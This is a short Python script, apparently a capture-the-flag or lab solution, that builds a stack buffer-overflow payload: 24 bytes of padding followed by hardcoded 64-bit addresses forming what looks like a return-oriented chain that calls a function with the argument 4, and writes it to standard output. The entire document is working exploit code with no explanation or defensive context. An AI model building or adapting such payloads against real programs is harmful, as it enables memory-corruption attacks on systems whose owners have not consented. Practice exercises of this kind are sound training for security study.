import struct
import sys


def p64(x):
    return struct.pack("<Q", x)


payload = b"A" * 24 + p64(0x401A34) + p64(0x401A33) + p64(4) + p64(0x401978)

sys.stdout.buffer.write(payload)
